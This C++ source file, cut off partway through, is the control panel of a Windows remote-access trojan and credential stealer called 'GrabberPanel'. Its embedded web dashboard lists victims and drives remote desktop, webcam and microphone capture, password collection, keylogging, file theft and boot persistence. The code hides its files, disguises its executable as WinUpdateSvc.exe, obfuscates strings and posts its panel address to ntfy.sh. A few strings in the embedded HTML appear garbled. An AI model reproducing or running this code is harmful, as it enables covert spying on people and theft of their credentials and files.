#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <bcrypt.h>
#include <iphlpapi.h>
#include <tlhelp32.h>
#include <winhttp.h>

#include "control_panel.h"
#include "paths.h"
#include "agent_defaults.h"
#include "file_utils.h"
#include "keylogger.h"
#include "media_capture.h"
#include "screenshots.h"
#include "stealth_runtime.h"

#include <algorithm>
#include <atomic>
#include <cerrno>
#include <cctype>
#include <chrono>
#include <cstdio>
#include <cstdlib>
#include <iterator>
#include <map>
#include <mutex>
#include <sstream>
#include <string>
#include <thread>
#include <utility>
#include <vector>

namespace {

constexpr char kDashboardHtml[] = R"HTML(<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Console</title>
<style>
:root{color-scheme:dark;--bg:#111318;--card:#1b1e25;--line:#303641;--accent:#6da8ff;--muted:#8c95a5;--ok:#52d273;--bad:#ff6b6b}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:#e8ebf0;font:14px system-ui,Segoe UI,sans-serif}
header{padding:18px 22px;border-bottom:1px solid var(--line);display:flex;gap:16px;align-items:center}
h1{font-size:20px;margin:0}main{padding:20px;display:grid;grid-template-columns:390px 1fr;gap:18px}
.card{background:var(--card);border:1px solid var(--line);border-radius:10px;padding:15px;margin-bottom:16px}
.clientbar{padding:14px 20px 0}.clientTable{width:100%;min-width:1000px;border-collapse:collapse}.clientTable th,.clientTable td{border:1px solid var(--line);padding:7px 8px;white-space:nowrap}.clientTable th{background:#243247;color:#d9e7ff}.clientTable tr.active td{background:#24304a}.thumb{width:76px;height:42px;object-fit:cover;border-radius:4px;cursor:pointer;border:1px solid #526078}
.menubar{display:flex;gap:7px;flex-wrap:wrap;padding:10px 20px}.menu-btn{display:flex;align-items:center;gap:7px;border:1px solid #465064;background:linear-gradient(#2a303b,#20252d);border-radius:6px;padding:7px 10px;color:#fff;cursor:pointer}.menu-btn:hover{border-color:var(--accent)}
@media(max-width:1200px){.clientbar{overflow-x:auto}}
.row{display:flex;gap:8px;flex-wrap:wrap}.btn{border:1px solid #495264;background:#252b35;color:#fff;border-radius:7px;padding:8px 12px;cursor:pointer}
.btn:hover{border-color:var(--accent)}.btn.primary{background:#315d9c;border-color:#5e8ed2}.btn.danger{background:#5a2529;border-color:#99434a}
.muted{color:var(--muted)}pre{white-space:pre-wrap;word-break:break-word;max-height:260px;overflow:auto;margin:8px 0 0}
#stream{width:100%;min-height:280px;background:#050608;border:1px solid var(--line);border-radius:8px;object-fit:contain;outline:none;cursor:crosshair}
#stream:focus{border-color:var(--accent);box-shadow:0 0 0 2px #6da8ff55}
table{width:100%;border-collapse:collapse}td,th{padding:7px 5px;border-bottom:1px solid var(--line);text-align:left}
td.path{cursor:pointer;color:#9bc2ff}a{color:#9bc2ff}.pill{display:inline-block;padding:3px 8px;border-radius:999px;background:#253241;color:#bcd5ff}
dialog{background:var(--card);color:#e8ebf0;border:1px solid var(--line);border-radius:10px;width:min(900px,94vw)}dialog textarea{width:100%;height:55vh;background:#0c0e12;color:#dfe6f1;border:1px solid var(--line);border-radius:8px;padding:10px;font:13px ui-monospace,Consolas,monospace}dialog::backdrop{background:#0009}.toolbar{gap:8px;align-items:center}.toolbar input[type=file]{display:none}
@media(max-width:900px){main{grid-template-columns:1fr}}
</style></head><body>
<header><h1>Client Manager</h1><span id="statusPill" class="pill">connecting</span><span class="muted" id="endpoint"></span></header>
<div class="clientbar"><table class="clientTable"><thead><tr><th>Screen</th><th>Name</th><th>IP</th><th>PC</th><th>User</th><th>Install Date</th><th>Flag</th><th>Country</th><th>Operating System</th><th>Cam</th><th>Ver</th><th>Ping</th><th>Active Window</th></tr></thead><tbody id="clientBody"></tbody></table></div>
<div class="menubar"><button class="menu-btn" onclick="focusDesktop()">[RD] Remote Desktop</button><button class="menu-btn" onclick="showWebcam()">[CAM] Remote Cam</button><button class="menu-btn" onclick="recordMic()">[MIC] Microphone</button><button class="menu-btn" onclick="collect()">[KEY] Get Passwords</button><button class="menu-btn" onclick="keylog('start')">[LOG] Keylogger</button><button class="menu-btn" onclick="keylog('stop')">[STOP] Keylogger</button><button class="menu-btn" onclick="loadFiles('')">[DIR] Manager</button><button class="menu-btn" onclick="loadFiles('')">Open Folder</button></div>
<main>
<section>
<div class="card"><h3>Control</h3><div class="row">
<button class="btn primary" onclick="collect()">Collect now</button>
<button class="btn" onclick="refresh()">Refresh</button>
<button class="btn" onclick="installPersistence()">Install boot persistence</button>
</div><div class="row" style="margin-top:10px">
<button class="btn" onclick="keylog('start')">Start keylogger</button>
<button class="btn danger" onclick="keylog('stop')">Stop keylogger</button>
</div><pre id="status">Loading...</pre></div>
<div class="card"><h3>Files</h3><div class="row toolbar"><button class="btn" onclick="loadFiles('')">Root</button><button class="btn" onclick="upDir()">Up</button><button class="btn" onclick="newFolder()">New folder</button><button class="btn" onclick="fileInput.click()">Upload</button><span class="muted" id="currentPath">/</span></div><input id="fileInput" type="file" multiple onchange="uploadFiles(this.files)">
<table><thead><tr><th>Path</th><th>Size</th><th></th></tr></thead><tbody id="files"></tbody></table></div>
</section>
<section>
<div class="card"><h3>Live screen</h3><img id="stream" tabindex="0" alt="Live screen"><div class="muted" id="streamInfo">Click the screen, then use mouse and keyboard. 2 FPS.</div></div>
<div class="card"><h3>Log</h3><pre id="log"></pre></div>
</section></main>
<dialog id="editor"><h3 id="editorTitle">Edit file</h3><textarea id="editorText" spellcheck="false"></textarea><div class="row" style="margin-top:10px"><button class="btn primary" onclick="saveEditor()">Save</button><button class="btn" onclick="editor.close()">Close</button></div></dialog>
<dialog id="mediaDialog"><h3 id="mediaTitle">Remote media</h3><div id="mediaBody"></div><div class="row" style="margin-top:10px"><button class="btn" onclick="mediaDialog.close()XOBF(">Close</button></div></dialog>
<script>
const params=new URLSearchParams(location.search);let token=params.get('token')||localStorage.getItem('panelToken')||'';
if(params.get('token')){localStorage.setItem('panelToken',params.get('token'));history.replaceState(null,'',location.pathname)}
const q=p=>p+(p.includes('?')?'&':'?')+'token='+encodeURIComponent(token);
async function api(path,method='GET',data=null,raw=false){const options={method,headers:{}};if(data!==null){if(raw){options.body=data;options.headers['Content-Type']='application/octet-stream'}else{options.body=JSON.stringify(data);options.headers['Content-Type']='application/json'}}const r=await fetch(q(path),options);if(!r.ok)throw new Error(await r.text());return r.headers.get('content-type')?.includes('json')?r.json():r.text()}
let clients=[],selectedClient='',remoteActive=false;
async function command(type,payload={}){if(!selectedClient)throw new Error('No client selected');const queued=await api('/api/client/command','POST',{client:selectedClient,type,payload});const id=queued.request_id;if(!id)throw new Error('Command queue failed');for(let i=0;i<160;i++){const result=await api('/api/client/result?id='+encodeURIComponent(id));if(!result.pending)return result;await new Promise(r=>setTimeout(r,200))}throw new Error('Command timeout')}
async function fire(type,payload={}){if(!selectedClient)return;try{await api('/api/client/command','POST',{client:selectedClient,type,payload})}catch(e){}}
function renderClients(){const body=document.getElementById('clientBody');if(!body)return;body.innerHTML='';for(const c of clients){const tr=document.createElement('tr');if(c.id===selectedClient)tr.className='active';const values=[`<img class=")thumb" src="${q('/api/client/screen?client='+encodeURIComponent(c.id)+'&ts='+Date.now())}" onerror="this.style.visibility='hidden'">`,c.name,c.ip,c.computer,c.user,c.install_date,c.flag,c.country,c.os,c.cam,c.ver,(c.ping_ms??'')+' ms',c.active_window];for(let i=0;i<values.length;i++){const td=document.createElement('td');if(i===0)td.innerHTML=values[i];else td.textContent=(values[i]??'-');tr.appendChild(td)}tr.onclick=()=>{selectedClient=c.id;remoteActive=false;renderClients();loadFiles('')};body.appendChild(tr)}document.getElementById('statusPill').textContent=clients.length?clients.length+' client(s)':'no clients'}
async function refresh(){try{const data=await api('/api/clients'),previous=selectedClient;clients=data.clients||[];if(!selectedClient&&clients.length)selectedClient=clients[0].id;if(!clients.some(c=>c.id===selectedClient))selectedClient=clients[0]?.id||'';renderClients();document.getElementById('status').textContent=JSON.stringify(data,null,2);document.getElementById('log').textContent=await api('/api/log');if(selectedClient&&selectedClient!==previous)loadFiles('')}catch(e){document.getElementById('status').textContent=e.message}}
async function collect(){try{await command('collect');setTimeout(()=>loadFiles(''),1000)}catch(e){alert(e.message)}}
async function installPersistence(){try{await api('/api/persistence/install','POST');setTimeout(refresh,500)}catch(e){alert(e.message)}}
async function keylog(action){try{await command(action==='start'?'keylog_start':'keylog_stop')}catch(e){alert(e.message)}}
function focusDesktop(){if(!selectedClient)return alert('No client selected');remoteActive=true;fire('remote_start');stream.scrollIntoView({behavior:'smooth',block:'center'});setTimeout(()=>stream.focus(),350)}
function showWebcam(){if(!selectedClient)return alert('No client selected');document.getElementById('mediaTitle').textContent='Remote Cam';document.getElementById('mediaBody').innerHTML='<p class="muted">Capturing...</p>';mediaDialog.showModal();command('webcam').then(r=>{if(!r.ok)throw new Error('capture failed');document.getElementById('mediaBody').innerHTML='<img style="width:100%;max-height:70vh;object-fit:contain" src="data:'+r.mime+';base64,'+r.data+'">'}).catch(e=>document.getElementById('mediaBody').textContent=e.message)}
async function recordMic(){if(!selectedClient)return alert('No client selected');document.getElementById('mediaTitle').textContent='Microphone';document.getElementById('mediaBody').innerHTML='<p class="muted">Recording 12 seconds...</p>';mediaDialog.showModal();try{const r=await command('microphone');if(!r.ok)throw new Error('capture failed');const bytes=Uint8Array.from(atob(r.data),c=>c.charCodeAt(0)),url=URL.createObjectURL(new Blob([bytes],{type:r.mime}));document.getElementById('mediaBody').innerHTML='<audio controls autoplay style="width:100%" src="'+url+'"></audio><p><a download="microphone.wav" href="'+url+'">Download WAV</a></p>'}catch(e){document.getElementById('mediaBody').textContent=e.message}}
let current='',editorPath='';
const fileInput=document.getElementById('fileInput'),editor=document.getElementById('editor');
function fmtSize(n){if(!n)return '';if(n<1024)return n+' B';if(n<1048576)return (n/1024).toFixed(1)+' KB';return (n/1048576).toFixed(2)+' MB'}
function addButton(cell,label,fn,danger=false){const b=document.createElement('button');b.className='btn'+(danger?' danger':'');b.textContent=label;b.onclick=fn;cell.appendChild(b);cell.appendChild(document.createTextNode(' '))}
async function loadFiles(path){if(!selectedClient)return;try{current=path;document.getElementById('currentPath').textContent='/'+(path||'');const data=await command('file_list',{path});const body=document.getElementById('files');body.innerHTML='';for(const e of data.entries||[]){const tr=document.createElement('tr');const name=document.createElement('td');name.className='path';name.textContent=(e.directory?'[DIR] ':'')+e.name;name.onclick=()=>e.directory?loadFiles(e.path):editFile(e.path);tr.appendChild(name);const size=document.createElement('td');size.textContent=e.directory?'':fmtSize(e.size);tr.appendChild(size);const actions=document.createElement('td');if(!e.directory){addButton(actions,'Edit',()=>editFile(e.path));addButton(actions,'Download',()=>download(e.path));}addButton(actions,'Rename',()=>renamePath(e.path));addButton(actions,'Move',()=>movePath(e.path));addButton(actions,'Delete',()=>del(e.path),true);tr.appendChild(actions);body.appendChild(tr)}}catch(e){alert(e.message)}}
async function download(path){try{const r=await command('file_download',{path});const bytes=Uint8Array.from(atob(r.data),c=>c.charCodeAt(0)),url=URL.createObjectURL(new Blob([bytes]));const a=document.createElement('a');a.href=url;a.download=(r.name||path).split('\\').pop();a.click();setTimeout(()=>URL.revokeObjectURL(url),2000)}catch(e){alert(e.message)}}
async function del(path){if(!confirm('Delete '+path+'?'))return;try{await command('file_delete',{path});loadFiles(current)}catch(e){alert(e.message)}}
function upDir(){if(!current)return;const parts=current.split('\\').filter(Boolean);parts.pop();loadFiles(parts.join('\\'))}
async function newFolder(){const name=prompt('Folder name');if(!name)return;try{await command('file_mkdir',{path:current?current+'\\'+name:name});loadFiles(current)}catch(e){alert(e.message)}}
async function fileToB64(file){const bytes=new Uint8Array(await file.arrayBuffer());let bin='';for(let i=0;i<bytes.length;i+=8192)bin+=String.fromCharCode(...bytes.subarray(i,i+8192));return btoa(bin)}
async function uploadFiles(files){for(const file of files){try{await command('file_upload',{path:current?current+'\\'+file.name:file.name,data:await fileToB64(file)})}catch(e){alert(file.name+': '+e.message)}}fileInput.value='';loadFiles(current)}
async function editFile(path){try{const data=await command('file_read',{path});if(!data.text){alert('Binary file');return}editorPath=path;document.getElementById('editorTitle').textContent=path;document.getElementById('editorText').value=data.content;editor.showModal()}catch(e){alert(e.message)}}
async function saveEditor(){try{await command('file_write',{path:editorPath,content:document.getElementById('editorText').value});editor.close();loadFiles(current)}catch(e){alert(e.message)}}
async function renamePath(path){const name=prompt('New name',path.split('\\').pop());if(!name)return;try{await command('file_rename',{path,name});loadFiles(current)}catch(e){alert(e.message)}}
async function movePath(path){const target=prompt('New relative path',path);if(!target)return;try{await command('file_move',{path,to:target});loadFiles(current)}catch(e){alert(e.message)}}
const stream=document.getElementById('stream');
function screenPoint(ev){const r=stream.getBoundingClientRect(),nw=stream.naturalWidth||r.width,nh=stream.naturalHeight||r.height,s=Math.min(r.width/nw,r.height/nh),w=nw*s,h=nh*s,left=r.left+(r.width-w)/2,top=r.top+(r.height-h)/2;return{x:Math.max(0,Math.min(1,(ev.clientX-left)/w)),y:Math.max(0,Math.min(1,(ev.clientY-top)/h))}}
function mouse(data){fire('input_mouse',data)}
let lastMove=0;
stream.addEventListener('pointerdown',e=>{if(!remoteActive)return;e.preventDefault();stream.focus();stream.setPointerCapture(e.pointerId);const p=screenPoint(e);mouse({action:'move',...p,button:e.button});mouse({action:'down',...p,button:e.button})});
stream.addEventListener('pointermove',e=>{if(remoteActive&&e.buttons){const now=Date.now();if(now-lastMove>35){lastMove=now;mouse({action:'move',...screenPoint(e)})}}});
stream.addEventListener('pointerup',e=>{if(!remoteActive)return;e.preventDefault();mouse({action:'up',...screenPoint(e),button:e.button})});
stream.addEventListener('contextmenu',e=>e.preventDefault());
stream.addEventListener('wheel',e=>{if(!remoteActive)return;e.preventDefault();mouse({action:'wheel',delta:Math.sign(e.deltaY)*120,...screenPoint(e)})},{passive:false});
function keyData(e,down){return{code:e.code,key:e.key,down,ctrl:e.ctrlKey,shift:e.shiftKey,alt:e.altKey,meta:e.metaKey}}
stream.addEventListener('keydown',e=>{if(!remoteActive||e.key==='F5'||e.key==='F12')return;e.preventDefault();if(e.key.length===1&&!e.ctrlKey&&!e.altKey&&!e.metaKey){fire('input_text',{text:e.key})}else{fire('input_key',keyData(e,true))}});
stream.addEventListener('keyup',e=>{if(!remoteActive||e.key==='F5'||e.key==='F12')return;e.preventDefault();if(!(e.key.length===1&&!e.ctrlKey&&!e.altKey&&!e.metaKey)){fire('input_key',keyData(e,false))}});
document.getElementById('endpoint').textContent=location.origin;
let frameTimer=null;
async function frameTick(){if(remoteActive&&selectedClient){stream.src=q('/api/client/screen?client='+encodeURIComponent(selectedClient)+'&ts='+Date.now())}setTimeout(frameTick,350)}
refresh();loadFiles('');setInterval(refresh,4000);frameTick();
</script></body></html>)HTML";

struct AgentCommand {
    std::string id;
    std::string type;
    std::string payload;
    bool delivered = false;
};

struct RemoteAgentState {
    std::string id;
    std::string status_json;
    std::string latest_frame;
    std::chrono::steady_clock::time_point last_seen;
    bool remote_active = false;
    std::vector<AgentCommand> commands;
    std::map<std::string, std::string> results;
};

std::mutex g_agents_mutex;
std::map<std::string, RemoteAgentState> g_agents;
std::atomic<uint64_t> g_request_counter{1};

std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            return std::wstring(buffer.data(), copied);
        }
        buffer.resize(buffer.size() * 2);
    }
}

bool process_running(const wchar_t* name) {
    HANDLE snapshot =
        CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    bool found = false;
    if (Process32FirstW(snapshot, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, name) == 0) {
                found = true;
                break;
            }
        } while (Process32NextW(snapshot, &entry));
    }
    CloseHandle(snapshot);
    return found;
}

bool mutex_exists(const wchar_t* name) {
    HANDLE mutex = OpenMutexW(SYNCHRONIZE, FALSE, name);
    if (!mutex) return false;
    CloseHandle(mutex);
    return true;
}

std::wstring panel_state_dir() {
    wchar_t portable[8] = {};
    const bool portable_process =
        module_path().find(L"\\Temp\\GrabberPanel\\") !=
        std::wstring::npos;
    if (portable_process ||
        (GetEnvironmentVariableW(L"GRABBER_PANEL_PORTABLE", portable,
                                 std::size(portable)) > 0 &&
         wcscmp(portable, L"1") == 0)) {
        wchar_t temp[MAX_PATH] = {};
        GetTempPathW(MAX_PATH, temp);
        const std::wstring dir =
            join_path(temp, L"GrabberPanel");
        ensure_directory(dir);
        SetFileAttributesW(dir.c_str(), FILE_ATTRIBUTE_HIDDEN);
        return dir;
    }
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    const std::wstring dir =
        join_path(local, L"Microsoft\\Windows");
    ensure_directory(dir);
    return dir;
}

std::string random_hex(size_t bytes) {
    std::vector<unsigned char> data(bytes);
    if (BCryptGenRandom(nullptr, data.data(),
                        static_cast<ULONG>(data.size()),
                        BCRYPT_USE_SYSTEM_PREFERRED_RNG) != 0) {
        return XOBF("change-this-panel-token");
    }
    static constexpr char hex[] = "0123456789abcdef";
    std::string result;
    result.reserve(bytes * 2);
    for (unsigned char byte : data) {
        result.push_back(hex[byte >> 4]);
        result.push_back(hex[byte & 0x0f]);
    }
    return result;
}

std::string load_or_create_token() {
    wchar_t configured[512] = {};
    if (GetEnvironmentVariableW(XOBFW(L"GRABBER_PANEL_TOKEN"), configured,
                                std::size(configured)) > 0 &&
        wcslen(configured) >= 16) {
        return narrow_utf8(configured);
    }
    const std::wstring path =
        join_path(panel_state_dir(), XOBFW(L"PanelToken.txt"));
    std::vector<BYTE> bytes;
    if (read_all_bytes(path, bytes) && !bytes.empty()) {
        std::string token(bytes.begin(), bytes.end());
        while (!token.empty() &&
               (token.back() == '\r' || token.back() == '\n')) {
            token.pop_back();
        }
        if (token.size() >= 16) return token;
    }
    if (!default_agent_token().empty()) {
        const std::string token = narrow_utf8(default_agent_token());
        write_utf8_file(path, token + "\r\n");
        SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_HIDDEN);
        return token;
    }
    const std::string token = random_hex(32);
    write_utf8_file(path, token + "\r\n");
    SetFileAttributesW(path.c_str(), FILE_ATTRIBUTE_HIDDEN);
    return token;
}

std::wstring env_string(const wchar_t* name,
                        const wchar_t* fallback) {
    wchar_t value[1024] = {};
    const DWORD length =
        GetEnvironmentVariableW(name, value, std::size(value));
    return length > 0 && length < std::size(value)
        ? std::wstring(value, length)
        : std::wstring(fallback);
}

std::string url_decode(const std::string& value) {
    std::string result;
    for (size_t i = 0; i < value.size(); ++i) {
        if (value[i] == '%' && i + 2 < value.size()) {
            const auto digit = [](char ch) -> int {
                if (ch >= '0' && ch <= '9') return ch - '0';
                if (ch >= 'a' && ch <= 'f') return ch - 'a' + 10;
                if (ch >= 'A' && ch <= 'F') return ch - 'A' + 10;
                return -1;
            };
            const int high = digit(value[i + 1]);
            const int low = digit(value[i + 2]);
            if (high >= 0 && low >= 0) {
                result.push_back(static_cast<char>((high << 4) | low));
                i += 2;
                continue;
            }
        }
        result.push_back(value[i] == '+' ? ' ' : value[i]);
    }
    return result;
}

std::string query_value(const std::string& query,
                        const std::string& key) {
    const std::string marker = key + "=";
    size_t position = query.find(marker);
    while (position != std::string::npos) {
        if (position == 0 || query[position - 1] == '&') {
            const size_t start = position + marker.size();
            const size_t end = query.find('&', start);
            return url_decode(query.substr(
                start, end == std::string::npos ? std::string::npos
                                                : end - start));
        }
        position = query.find(marker, position + marker.size());
    }
    return {};
}

std::string json_escape(const std::string& value) {
    std::string result;
    for (char ch : value) {
        switch (ch) {
            case '\\': result += "\\\\"; break;
            case '"': result += "\\\""; break;
            case '\r': result += "\\r"; break;
            case '\n': result += "\\n"; break;
            case '\t': result += "\\t"; break;
            default:
                if (static_cast<unsigned char>(ch) >= 0x20) {
                    result.push_back(ch);
                }
        }
    }
    return result;
}

std::string json_field_string(const std::string& json,
                              const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return {};
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return {};
    position = json.find('"', position + 1);
    if (position == std::string::npos) return {};

    std::string result;
    bool escaped = false;
    for (++position; position < json.size(); ++position) {
        const char ch = json[position];
        if (escaped) {
            switch (ch) {
                case 'n': result.push_back('\n'); break;
                case 'r': result.push_back('\r'); break;
                case 't': result.push_back('\t'); break;
                case 'b': result.push_back('\b'); break;
                case 'f': result.push_back('\f'); break;
                case '"': result.push_back('"'); break;
                case '\\': result.push_back('\\'); break;
                case '/': result.push_back('/'); break;
                case 'u': {
                    if (position + 4 >= json.size()) return result;
                    unsigned code = 0;
                    for (int i = 0; i < 4; ++i) {
                        const char hex = json[++position];
                        code <<= 4;
                        if (hex >= '0' && hex <= '9') code |= hex - '0';
                        else if (hex >= 'a' && hex <= 'f')
                            code |= hex - 'a' + 10;
                        else if (hex >= 'A' && hex <= 'F')
                            code |= hex - 'A' + 10;
                        else return result;
                    }
                    if (code <= 0x7f) {
                        result.push_back(static_cast<char>(code));
                    } else if (code <= 0x7ff) {
                        result.push_back(
                            static_cast<char>(0xc0 | (code >> 6)));
                        result.push_back(
                            static_cast<char>(0x80 | (code & 0x3f)));
                    } else {
                        result.push_back(
                            static_cast<char>(0xe0 | (code >> 12)));
                        result.push_back(static_cast<char>(
                            0x80 | ((code >> 6) & 0x3f)));
                        result.push_back(
                            static_cast<char>(0x80 | (code & 0x3f)));
                    }
                    break;
                }
                default: result.push_back(ch); break;
            }
            escaped = false;
        } else if (ch == '\\') {
            escaped = true;
        } else if (ch == '"') {
            break;
        } else {
            result.push_back(ch);
        }
    }
    return result;
}

double json_field_number(const std::string& json,
                         const std::string& key,
                         double fallback = 0.0) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return fallback;
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return fallback;
    char* end = nullptr;
    const double value =
        std::strtod(json.c_str() + position + 1, &end);
    return end == json.c_str() + position + 1 ? fallback : value;
}

bool json_field_bool(const std::string& json, const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return false;
    position = json.find(':', position + marker.size());
    if (position == std::string::npos) return false;
    ++position;
    while (position < json.size() &&
           std::isspace(static_cast<unsigned char>(json[position]))) {
        ++position;
    }
    return json.compare(position, 4, "true") == 0;
}

std::string json_object_field(const std::string& json,
                              const std::string& key) {
    const std::string marker = "\"" + key + "\"";
    size_t position = json.find(marker);
    if (position == std::string::npos) return "{}";
    position = json.find('{', position + marker.size());
    if (position == std::string::npos) return "{}";
    int depth = 0;
    bool in_string = false, escaped = false;
    for (size_t i = position; i < json.size(); ++i) {
        const char ch = json[i];
        if (in_string) {
            if (escaped) escaped = false;
            else if (ch == '\\') escaped = true;
            else if (ch == '"') in_string = false;
        } else if (ch == '"') {
            in_string = true;
        } else if (ch == '{') {
            ++depth;
        } else if (ch == '}' && --depth == 0) {
            return json.substr(position, i - position + 1);
        }
    }
    return "{}";
}

bool send_all(SOCKET socket, const void* data, size_t size) {
    const char* bytes = static_cast<const char*>(data);
    while (size > 0) {
        const int sent = send(socket, bytes,
                              static_cast<int>(std::min<size_t>(
                                  size, 1 << 20)),
                              0);
        if (sent <= 0) return false;
        bytes += sent;
        size -= static_cast<size_t>(sent);
    }
    return true;
}

bool send_all(SOCKET socket, const std::string& data) {
    return send_all(socket, data.data(), data.size());
}

void send_response(SOCKET socket, int status, const char* reason,
                   const std::string& content_type,
                   const std::string& body) {
    std::ostringstream header;
    header << "HTTP/1.1 " << status << " " << reason << "\r\n"
           << "Content-Type: " << content_type << "\r\n"
           << "Content-Length: " << body.size() << "\r\n"
           << "Cache-Control: no-store\r\n"
           << "Connection: close\r\n\r\n";
    send_all(socket, header.str());
    send_all(socket, body);
}

std::wstring persistent_executable(const wchar_t* name) {
    return join_path(panel_state_dir(), name);
}

std::string local_ipv4() {
    ULONG size = 0;
    GetAdaptersInfo(nullptr, &size);
    if (size == 0) return "";
    std::vector<BYTE> buffer(size);
    PIP_ADAPTER_INFO adapters =
        reinterpret_cast<PIP_ADAPTER_INFO>(buffer.data());
    if (GetAdaptersInfo(adapters, &size) != NO_ERROR) return "";
    for (PIP_ADAPTER_INFO adapter = adapters; adapter;
         adapter = adapter->Next) {
        const std::string address = adapter->IpAddressList.IpAddress.String;
        if (!address.empty() && address != "0.0.0.0" &&
            address != "127.0.0.1") {
            return address;
        }
    }
    return "";
}

std::string windows_version() {
    OSVERSIONINFOW version = {};
    version.dwOSVersionInfoSize = sizeof(version);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    using RtlGetVersionFn = LONG(WINAPI*)(OSVERSIONINFOW*);
    const auto rtl_get_version = reinterpret_cast<RtlGetVersionFn>(
        ntdll ? GetProcAddress(ntdll, "RtlGetVersion") : nullptr);
    if (!rtl_get_version || rtl_get_version(&version) != 0) {
        return "Windows";
    }
    return "Windows " + std::to_string(version.dwMajorVersion) + "." +
           std::to_string(version.dwMinorVersion) + " build " +
           std::to_string(version.dwBuildNumber);
}

std::string user_name() {
    wchar_t value[256] = {};
    DWORD size = std::size(value);
    return GetUserNameW(value, &size)
        ? narrow_utf8(std::wstring(value, size - 1))
        : std::string();
}

std::string computer_name() {
    wchar_t value[256] = {};
    DWORD size = std::size(value);
    return GetComputerNameW(value, &size)
        ? narrow_utf8(std::wstring(value, size))
        : std::string();
}

std::string country_code() {
    wchar_t locale[LOCALE_NAME_MAX_LENGTH] = {};
    if (!GetUserDefaultLocaleName(locale, std::size(locale))) return "";
    const std::wstring text(locale);
    const size_t separator = text.find_last_of(L'-');
    return separator == std::wstring::npos
        ? std::string()
        : narrow_utf8(text.substr(separator + 1));
}

std::string active_window_title() {
    wchar_t title[1024] = {};
    GetWindowTextW(GetForegroundWindow(), title, std::size(title));
    return narrow_utf8(title);
}

std::string install_date() {
    std::wstring path = persistent_executable(L"WinUpdateSvc.exe");
    if (!file_exists(path)) path = module_path();
    WIN32_FILE_ATTRIBUTE_DATA data = {};
    if (!GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &data)) {
        return "";
    }
    SYSTEMTIME time = {};
    if (!FileTimeToSystemTime(&data.ftCreationTime, &time)) return "";
    char output[64] = {};
    sprintf(output, "%04u-%02u-%02u %02u:%02u", time.wYear, time.wMonth,
            time.wDay, time.wHour, time.wMinute);
    return output;
}

bool spawn_process(const std::wstring& path,
                   const std::wstring& arguments = L"") {
    if (!file_exists(path)) return false;
    std::wstring command = L"\"" + path + L"\"";
    if (!arguments.empty()) command += L" " + arguments;
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    const bool started = CreateProcessW(
        path.c_str(), command.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &process) != FALSE;
    if (started) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    }
    return started;
}

bool spawn_collector_keep_output() {
    SetEnvironmentVariableW(L"GRABBER_KEEP_OUTPUT", L"1");
    const bool started = spawn_process(
        disguised_host_path(), L"--collect");
    SetEnvironmentVariableW(L"GRABBER_KEEP_OUTPUT", nullptr);
    return started;
}

bool publish_rendezvous(const std::string& url) {
    const std::string topic = narrow_utf8(rendezvous_topic());
    if (topic.empty() || url.empty()) return false;
    HINTERNET session = WinHttpOpen(
        L"GrabberRendezvous/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!session) return false;
    WinHttpSetTimeouts(session, 15000, 15000, 30000, 30000);
    HINTERNET connection = WinHttpConnect(
        session, L"ntfy.sh", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!connection) {
        WinHttpCloseHandle(session);
        return false;
    }
    const std::wstring path = L"/" + widen_utf8(topic);
    HINTERNET request = WinHttpOpenRequest(
        connection, L"POST", path.c_str(), nullptr, WINHTTP_NO_REFERER,
        WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!request) {
        WinHttpCloseHandle(connection);
        WinHttpCloseHandle(session);
        return false;
    }
    const wchar_t headers[] =
        L"Content-Type: text/plain\r\nTitle: GrabberPanel\r\n";
    const BOOL sent = WinHttpSendRequest(
        request, headers, static_cast<DWORD>(wcslen(headers)),
        const_cast<char*>(url.data()), static_cast<DWORD>(url.size()),
        static_cast<DWORD>(url.size()), 0);
    const bool received =
        sent && WinHttpReceiveResponse(request, nullptr);
    DWORD status = 0;
    DWORD status_size = sizeof(status);
    if (received) {
        WinHttpQueryHeaders(
            request,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_size,
            WINHTTP_NO_HEADER_INDEX);
    }
    WinHttpCloseHandle(request);
    WinHttpCloseHandle(connection);
    WinHttpCloseHandle(session);

    const std::wstring status_path =
        join_path(panel_state_dir(), L"RendezvousStatus.txt");
    const std::string line =
        "url=" + url + "\r\nhttp_status=" + std::to_string(status) +
        "\r\npublished=" + (received && status == 200 ? "1" : "0") +
        "\r\n";
    write_utf8_file(status_path, line);
    SetFileAttributesW(status_path.c_str(), FILE_ATTRIBUTE_HIDDEN);
    return received && status == 200;
}

void ssh_tunnel_worker(unsigned short port) {
    wchar_t temp[MAX_PATH] = {};
